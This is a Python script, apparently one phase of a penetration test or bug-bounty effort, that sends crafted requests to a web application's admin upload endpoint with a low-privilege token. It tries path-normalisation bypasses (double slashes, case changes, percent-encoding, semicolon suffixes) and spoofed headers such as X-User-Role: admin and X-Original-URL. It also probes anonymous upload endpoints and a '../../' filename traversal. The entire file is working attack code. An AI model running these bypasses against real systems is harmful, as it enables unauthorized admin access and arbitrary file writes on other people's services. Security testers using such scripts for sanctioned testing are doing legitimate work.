#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""phase14b: admin/upload bypass variants (low-priv token) + upload endpoint behavior."""
import json, os, sys, time, base64
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(ROOT, "phase4"))
from bbr_client import send, jbody, BASE
P = "http://127.0.0.1:7897"
T = open(os.path.join(HERE, "token_p14.txt"), encoding="utf-8").read().strip()
out = []
PNG = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==")
TAG = "p14" + "".join(chr(97 + (b % 26)) for b in os.urandom(5))

def call(tag, method, path, token=None, files=None, form=None, body=None, headers=None, timeout=35, gap=1.25, limit=900):
    r = send(method, path, token=token, json_body=body, form=form, files=files, headers=headers, proxy=P, timeout=timeout)
    j = jbody(r, limit)
    rec = {"tag": tag, "method": method, "path": path, "auth": bool(token), "headers_sent": list((headers or {}).keys()),
           "status": r.get("status"), "ms": r.get("ms"), "body": j}
    out.append(rec)
    print(tag, r.get("status"), json.dumps(j, ensure_ascii=False)[:330], flush=True)
    if gap:
        time.sleep(gap)
    return r, j

pngfile = [("file", TAG + ".png", "image/png", PNG)]
txtfile = [("file", TAG + ".txt", "text/plain", ("p14" + TAG + "\n").encode())]

# ---- A: /api/admin/upload variants with low-priv token ----
call("admin_upload_base", "POST", "/api/admin/upload", token=T, files=pngfile)
call("admin_upload_slash", "POST", "/api/admin/upload/", token=T, files=pngfile)
call("admin_upload_dslash", "POST", "/api/admin//upload", token=T, files=pngfile)
call("admin_upload_dslash2", "POST", "//api/admin/upload", token=T, files=pngfile)
call("admin_upload_upper", "POST", "/api/ADMIN/upload", token=T, files=pngfile)
call("admin_upload_pct", "POST", "/api/admin/%75pload", token=T, files=pngfile)
call("admin_upload_semicolon", "POST", "/api/admin/upload;.json", token=T, files=pngfile)
call("admin_upload_xff", "POST", "/api/admin/upload", token=T, files=pngfile,
     headers={"X-Forwarded-For": "127.0.0.1", "X-Real-IP": "127.0.0.1"})
call("admin_upload_xfu", "POST", "/api/admin/upload", token=T, files=pngfile,
     headers={"X-Forwarded-User": "kftzc", "X-User-Role": "admin"})
call("admin_upload_xorig", "POST", "/api/admin/upload", token=T, files=pngfile,
     headers={"X-Original-URL": "/api/admin/upload", "X-Rewrite-URL": "/api/admin/upload"})
call("admin_upload_override", "POST", "/api/admin/upload", token=T, files=pngfile,
     headers={"X-HTTP-Method-Override": "POST", "X-Admin": "1"})
call("settings_post_tok", "POST", "/api/settings", token=T, body={"site_main_title": "x"})
call("admin_test_oss_tok", "POST", "/api/admin/test-oss", token=T, body={})
call("admin_dashboard_tok", "GET", "/api/admin/monitoring/dashboard", token=T)

# ---- B: upload endpoints ----
call("order_upload_image_anon", "POST", "/api/order/upload-image", files=pngfile)
call("order_upload_image_txt_anon", "POST", "/api/order/upload-image", files=txtfile)
call("zagent_avatar_anon", "POST", "/api/zagent/avatar", files=pngfile)
call("chat_upload_image_anon", "POST", "/api/chat/upload-image", files=pngfile)
call("auth_avatar_upload_tok", "POST", "/api/auth/avatar/upload", token=T, files=pngfile)
call("order_upload_traversal", "POST", "/api/order/upload-image", files=[("file", "../../" + TAG + ".png", "image/png", PNG)])

json.dump(out, open(os.path.join(HERE, "evidence", "p14_uploads_authz.json"), "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("saved; TAG=", TAG)
